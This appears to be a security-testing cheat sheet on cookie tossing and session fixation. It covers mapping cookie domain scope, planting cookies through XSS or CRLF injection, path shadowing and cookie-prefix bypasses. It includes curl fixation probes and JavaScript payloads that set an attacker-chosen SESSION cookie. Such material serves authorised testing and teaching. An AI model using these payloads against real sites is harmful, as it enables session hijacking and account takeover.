# Cookie Tossing / Session Fixation

> An attacker sets a cookie for a shared parent domain (or uses a sibling subdomain / path shadow) that overrides the legitimate session cookie, fixing the victim into the attacker's session.

## Summary

* [Tools](#tools)
* [Methodology](#methodology)
    * [Map Cookie Domain Scope](#map-cookie-domain-scope)
    * [Find the Planting Ground](#find-the-planting-ground)
    * [Confirm the Fix Target Reads the Cookie](#confirm-the-fix-target-reads-the-cookie)
    * [Path-Based Shadowing](#path-based-shadowing)
    * [Cookie Prefix Bypass](#cookie-prefix-bypass)
* [Payloads](#payloads)
* [Labs](#labs)
* [References](#references)

## Tools

* [Burp Suite - Repeater](https://portswigger.net/burp) - Craft cookie-setting and fixation requests
* [curl](https://curl.se) - Inspect `Set-Cookie` attributes and test fixation

## Methodology

### Map Cookie Domain Scope

Read the `Set-Cookie` from app, auth, api, and static subdomains. Which domains/paths can set which cookie names?

```bash
# What cookie does login set, and from which domain?
curl -s -D- -c jar https://auth.target.com/login -d "u=a&p=b" | grep -i set-cookie
```

If auth sets `SESSION` with `Domain=.target.com`, ANY host under target.com can also set `SESSION`.

### Find the Planting Ground

Look for a subdomain where an attacker can set cookies:

* Reflected/stored XSS → `document.cookie = 'SESSION=attacker_token'`
* User-content renderer (markdown, HTML export, link preview) with JS execution
* An open redirect + `javascript:` or a cookie-setting endpoint
* A subdomain that reflects a header into `Set-Cookie` (CRLF/cookie injection)

### Confirm the Fix Target Reads the Cookie

Send `Cookie: SESSION=<attacker-value>` to the app and check whether it accepts/uses it as the session.

```bash
# Fixation probe: does a pre-set cookie survive login as the session?
curl -s -c jar -b "SESSION=ATTACKER_ID" -D- https://app.target.com/login \
  -H "Cookie: SESSION=ATTACKER_ID" -d "u=victim&p=victimpw"
# -> if Set-Cookie does NOT replace it (or keeps the attacker id), fixation holds
```

### Path-Based Shadowing

The app sets `SESSION` on `/`; attacker sets `SESSION` on a path prefix (e.g., `/account/`) that the app reads in that subtree — shadow cookie wins.

### Cookie Prefix Bypass

* `__Secure-SESSION` requires Secure + HTTPS set. If the app READS without enforcing, try setting plain `SESSION`.
* If the app reads `__Host-SESSION` but an older code path reads `SESSION`, plant the plain variant.
* Check if the app ever issues the prefixed cookie over a non-Secure connection (downgrade).

## Payloads

```html
<!-- Planting ground: any subdomain the attacker can run JS on -->
<script>document.cookie = "SESSION=ATTACKER_SESSION_ID; domain=.target.com; path=/";</script>

<!-- Secure + path scoping for more specificity -->
<script>document.cookie = "SESSION=ATTACKER_SESSION_ID; domain=.target.com; path=/; secure";</script>

<!-- Path shadowing variant -->
<script>document.cookie = "SESSION=ATTACKER_SESSION_ID; path=/account";</script>
```

## Labs

* [PortSwigger - Session Management labs](https://portswigger.net/web-security/all-labs)
* [HackTheBox - Web Challenges](https://www.hackthebox.com)

## References

* [PortSwigger Research - Session fixation & cookie tossing](https://portswigger.net/web-security/session-fixation)
